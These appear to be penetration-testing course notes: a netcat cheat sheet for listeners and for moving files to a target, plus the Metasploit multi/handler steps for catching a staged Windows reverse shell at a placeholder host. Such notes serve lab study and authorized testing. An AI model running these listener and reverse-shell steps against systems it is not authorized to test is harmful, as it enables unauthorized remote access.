Refs:
* Staged vs. non-stage handler: https://buffered.io/posts/staged-vs-stageless-handlers/

## Netcat to establish connection
* Listen on TCP/UDP port: **nc -nlvp 4444**
* Connect to a netcat port: **nc -nv $ip 4444**
* Send a file using netcat: nc -nv $ip 4444 < /usr/share/windows-binaries/wget.exe
* Receive a file using netcat: nc -nlvp 4444 > incoming.exe
* Avoid using 4444 as other students may use it also.
* Set ftp to binary to upload exe file: ftp> binary

## Create shell listener FIRST
* For UNSTAGED reversed shell: **nc -nlvp 4444**
* For STAGED reversed shell: (Ref: this https://blog.rapid7.com/2009/12/28/exploiting-microsoft-iis-with-metasploit)
> * msfconsole
> * msf> use exploit/multi/handler
> * msf (handler) > **set PAYLOAD windows/shell/reverse_tcp**
> * msf (handler) > set LHOST 1.2.3.4
> * msf (handler) > set LPORT 8443
> * msf (handler) > set ExitOnSession false
> * msf (handler) > exploit -j
> * msf exploit(handler) > sessions -i 1
> * meterpreter > shell